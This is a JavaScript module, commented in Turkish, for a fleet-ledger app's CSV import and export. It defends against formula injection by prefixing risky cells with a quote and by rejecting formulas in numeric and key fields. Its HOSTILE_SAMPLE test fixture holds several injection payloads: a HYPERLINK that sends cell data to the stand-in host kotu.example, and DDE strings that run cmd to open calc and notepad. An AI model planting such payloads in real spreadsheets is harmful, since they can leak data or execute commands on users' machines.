import { parseNum } from './format.js';
import { normalizeTrHeader } from '../lib/parseMeter.js';

/**
 * OWASP "CSV Injection" korumalı içe/dışa aktarım.
 * = + - @ TAB CR ile başlayan hücreler, tablo yazılımında formül olarak yürütülmesin diye
 * başına tek tırnak (') eklenerek nötrlenir; tüm hücreler tırnaklanır ve iç tırnaklar ikilenir.
 */
const DANGER = /^[=+\-@\t\r]/;

export const isFormula = (v) => DANGER.test(String(v ?? ''));
export const neutralize = (v) => {
  const s = v == null ? '' : String(v);
  return DANGER.test(s) ? `'${s}` : s;
};
export const csvCell = (v) => `"${neutralize(v).replace(/"/g, '""')}"`;

export function toCSV(headers, rows, sep = ';') {
  return '\uFEFF' + [headers.map(csvCell).join(sep), ...rows.map((r) => r.map(csvCell).join(sep))].join('\r\n');
}

export function downloadCSV(name, text) {
  const blob = new Blob([text], { type: 'text/csv;charset=utf-8' });
  const url = URL.createObjectURL(blob);
  const a = document.createElement('a');
  a.href = url;
  a.download = name;
  document.body.appendChild(a);
  a.click();
  a.remove();
  setTimeout(() => URL.revokeObjectURL(url), 1000);
}

/** RFC-4180 uyumlu ayrıştırıcı; ; veya , ayracını ilk satırdan algılar. */
export function parseCSV(text) {
  const src = String(text).replace(/^\uFEFF/, '');
  const first = src.split(/\r?\n/, 1)[0] || '';
  const sep = (first.match(/;/g) || []).length >= (first.match(/,/g) || []).length ? ';' : ',';
  const rows = [];
  let row = [];
  let cell = '';
  let q = false;
  for (let i = 0; i < src.length; i++) {
    const c = src[i];
    if (q) {
      if (c === '"' && src[i + 1] === '"') {
        cell += '"';
        i++;
      } else if (c === '"') q = false;
      else cell += c;
    } else if (c === '"') q = true;
    else if (c === sep) {
      row.push(cell);
      cell = '';
    } else if (c === '\n' || c === '\r') {
      if (c === '\r' && src[i + 1] === '\n') i++;
      row.push(cell);
      if (row.some((x) => x.trim() !== '')) rows.push(row);
      row = [];
      cell = '';
    } else cell += c;
  }
  row.push(cell);
  if (row.some((x) => x.trim() !== '')) rows.push(row);
  return { sep, rows };
}

export const LEDGER_HEADERS = ['tarih', 'arac_kodu', 'tur', 'aciklama', 'miktar', 'sayac', 'tutar', 'belge_no'];

function toISO(s) {
  const t = String(s).trim();
  if (/^\d{4}-\d{2}-\d{2}$/.test(t)) return t;
  const m = t.match(/^(\d{2})\.(\d{2})\.(\d{4})$/);
  return m ? `${m[3]}-${m[2]}-${m[1]}` : null;
}

/** Her satır için: OK · NOTR (formül nötrlendi, kabul) · RED (422/409, reddedildi). */
export function validateLedger(text, assets, today) {
  const { rows } = parseCSV(text);
  if (!rows.length) return { report: [], accepted: [] };
  const head = rows[0].map((h) => normalizeTrHeader(h).replace(/ı/g, 'i'));
  const missing = LEDGER_HEADERS.filter((h) => !head.includes(h));
  if (missing.length) return { report: [{ line: 1, status: 'RED', code: '422 BASLIK_EKSIK', msg: `Eksik sütun: ${missing.join(', ')}` }], accepted: [] };
  const col = Object.fromEntries(LEDGER_HEADERS.map((h) => [h, head.indexOf(h)]));
  const byKod = new Map(assets.map((a) => [a.kod.toUpperCase(), a]));
  const report = [];
  const accepted = [];
  rows.slice(1).forEach((r, k) => {
    const line = k + 2;
    const get = (h) => (r[col[h]] ?? '').trim();
    const flags = [];
    const textOf = (h) => {
      const v = get(h);
      if (isFormula(v)) flags.push(h);
      return neutralize(v);
    };
    const tarih = toISO(get('tarih'));
    const kod = get('arac_kodu').toUpperCase();
    const tur = get('tur').toUpperCase();
    const numRaw = { miktar: get('miktar'), sayac: get('sayac'), tutar: get('tutar') };
    const formulaNum = Object.entries(numRaw).find(([, v]) => isFormula(v));
    const aciklama = textOf('aciklama');
    const belge_no = textOf('belge_no');
    const a = byKod.get(kod.replace(/^'/, ''));
    let err = null;
    if (formulaNum) err = ['422 FORMUL_SAYISAL_ALAN', `"${formulaNum[0]}" alanında formül yükü: ${formulaNum[1].slice(0, 28)}`];
    else if (isFormula(kod)) err = ['422 FORMUL_ANAHTAR_ALAN', `arac_kodu formül ile başlıyor: ${kod.slice(0, 28)}`];
    else if (!tarih) err = ['422 TARIH_GECERSIZ', `"${get('tarih')}" → YYYY-AA-GG veya GG.AA.YYYY`];
    else if (tarih > today) err = ['422 GELECEK_TARIH', `${tarih} bugünden (${today}) ileri`];
    else if (!a) err = ['422 ARAC_YOK', `"${kod}" filo siciline kayıtlı değil`];
    else if (a.durum === 'ARSIV') err = ['409 VEHICLE_ARCHIVED', `${a.kod} arşivde · hareket yazılamaz`];
    else if (tur !== 'YAKIT' && tur !== 'BAKIM') err = ['422 TUR_GECERSIZ', `"${tur}" → YAKIT | BAKIM`];
    else if (['miktar', 'sayac', 'tutar'].some((h) => !Number.isFinite(parseNum(numRaw[h])))) err = ['422 SAYI_GECERSIZ', 'miktar / sayac / tutar sayısal olmalı'];
    if (err) {
      report.push({ line, status: 'RED', code: err[0], msg: err[1] });
      return;
    }
    const rec = { id: `CSV-${Date.now().toString(36).toUpperCase()}-${line}`, tarih, arac_id: a.id, kod: a.kod, tur, aciklama, miktar: parseNum(numRaw.miktar), birim: tur === 'YAKIT' ? 'L' : 'iş', sayac: parseNum(numRaw.sayac), tutar: parseNum(numRaw.tutar), belge_no, kaynak: 'csv' };
    accepted.push(rec);
    report.push(flags.length ? { line, status: 'NOTR', code: '200 FORMUL_NOTRLENDI', msg: `${flags.join(', ')} → başına ' eklendi, yürütülmez` } : { line, status: 'OK', code: '200 KABUL', msg: `${a.kod} · ${tur} · ${rec.miktar}` });
  });
  return { report, accepted };
}

export const HOSTILE_SAMPLE = [
  'tarih;arac_kodu;tur;aciklama;miktar;sayac;tutar;belge_no',
  '__D1__;DMP-01;YAKIT;Opet · Çatalca;312,4;__S1__;16494,72;FİŞ-88120',
  '__D2__;EKS-02;YAKIT;=HYPERLINK("http://kotu.example/x?d="&A1;"Tıkla");420;__S2__;22176;FİŞ-88121',
  '__D2__;HFT-04;BAKIM;Balata değişimi;1;__S3__;8400;@SUM(1+1)*cmd|\' /C calc\'!A0',
  '__D3__;DMP-05;YAKIT;Saha tankı T-02;+cmd|\' /C notepad\'!A0;214000;12000;FİŞ-88122',
  '__D3__;HFT-12;BAKIM;Arşivdeki araca yazma denemesi;1;99000;4200;FTR-00991',
  '2099-01-01;CKC-07;YAKIT;Gelecek tarihli fiş;300;400000;15840;FİŞ-88123',
  '__D1__;XXX-99;YAKIT;Sicilde olmayan araç;120;1000;6336;FİŞ-88124',
].join('\n');
